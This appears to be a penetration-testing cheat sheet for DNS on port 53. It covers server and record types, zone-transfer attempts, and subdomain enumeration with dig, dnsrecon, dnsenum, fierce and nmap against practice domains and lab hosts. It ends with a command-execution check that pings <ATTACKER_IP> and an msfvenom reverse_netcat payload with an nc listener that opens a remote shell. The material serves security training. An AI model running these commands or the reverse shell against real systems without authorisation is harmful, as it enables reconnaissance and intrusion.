# Port 53 - DNS (UDP/TCP)

Domain Name System (DNS) resolves domain names into IP addresses. DNS is mainly unencrypted (mitigated by DoT, DoH, or DNSCrypt) and stores records for mail servers, nameservers, verification, and aliases.

## DNS Server Types

| Server Type | Description |
| :--- | :--- |
| **DNS Root Server** | Responsible for Top-Level Domains (TLDs); 13 root servers coordinated by ICANN. |
| **Authoritative Nameserver** | Holds authority for a specific zone and answers queries with binding information. |
| **Non-authoritative Nameserver** | Collects zone info via recursive or iterative querying. |
| **Caching DNS Server** | Caches info from other name servers for a TTL determined by the authoritative server. |
| **Forwarding Server** | Forwards DNS queries to another DNS server. |
| **Resolver** | Performs name resolution locally on the computer or router. |

## DNS Records

| Record | Description |
| :--- | :--- |
| **A** | Returns IPv4 address of the domain. |
| **AAAA** | Returns IPv6 address of the domain. |
| **MX** | Returns responsible mail servers. |
| **NS** | Returns authoritative nameservers for the domain. |
| **TXT** | Arbitrary text (e.g., domain verification, SPF, DMARC). |
| **CNAME** | Alias for another domain name. |
| **PTR** | Reverse lookup (IP address to domain name). |
| **SOA** | Start of Authority; zone metadata and admin email. |

## Zone Transfer (AXFR - TCP 53)

Zone transfers synchronize zone files between primary (master) and secondary (slave) DNS servers. If `allow-transfer` is misconfigured (e.g., set to `any`), anyone can dump the entire zone file.

```bash
# Find nameservers
dig ns zonetransfer.me

# Attempt AXFR zone transfer
dig axfr inlanefreight.htb @10.129.14.128
dig axfr internal.inlanefreight.htb @10.129.14.128
dig axfr zonetransfer.me @nsztm2.digi.ninja
```

## DNS Enumeration

### `host`

```bash
host zonetransfer.me
host -t ns zonetransfer.me
host -l zonetransfer.me nsztm2.digi.ninja
```

### `nslookup` (Windows / Linux)

```text
nslookup
set querytype=ns
zonetransfer.me
server nsztm2.digi.ninja
ls -d nsztm2.digi.ninja
```

### Version Query (CHAOS)

```bash
dig CH TXT version.bind @10.129.120.85
```

### `dnsrecon`

```bash
./dnsrecon.py -d zonetransfer.me -z
dnsrecon -d zonetransfer.me -t axfr
```

### `dnsenum` (Subdomain Brute-Forcing)

```bash
dnsenum zonetransfer.me
dnsenum --dnsserver 10.129.14.128 --enum -p 0 -s 0 -o subdomains.txt -f /opt/useful/seclists/Discovery/DNS/subdomains-top1million-110000.txt inlanefreight.htb
```

### `fierce` & `dnsmap`

```bash
fierce zonetransfer.me
fierce --domain zonetransfer.me --subdomain-file /usr/share/seclists/Discovery/DNS/fierce-hostlist.txt

dnsmap zonetransfer.me -w /usr/share/wordlist/Seclists/discovery/DNS/fierce-hostlists.txt
```

### Nmap DNS Scripts

```bash
nmap --script=broadcast-dns-service-discovery zonetransfer.me
nmap -T5 -p 53 --script dns-brute zonetransfer.me
nmap --script dns-srv-enum --script-args "dns-srv-enum.domain='zonetransfer.me'"
```

## Telnet Connectivity & Command Execution Check

```bash
telnet $IP $PORT
```

If command execution is suspected, listen for ICMP locally and ping from the target:

```bash
sudo tcpdump ip proto \\icmp -i tun0
```

```text
.RUN ping <ATTACKER_IP> -c 1
```

If ICMP is received, catch a reverse shell:

```bash
nc -lnvp 4444
msfvenom -p cmd/unix/reverse_netcat LHOST=<ATTACKER_IP> LPORT=4444
```
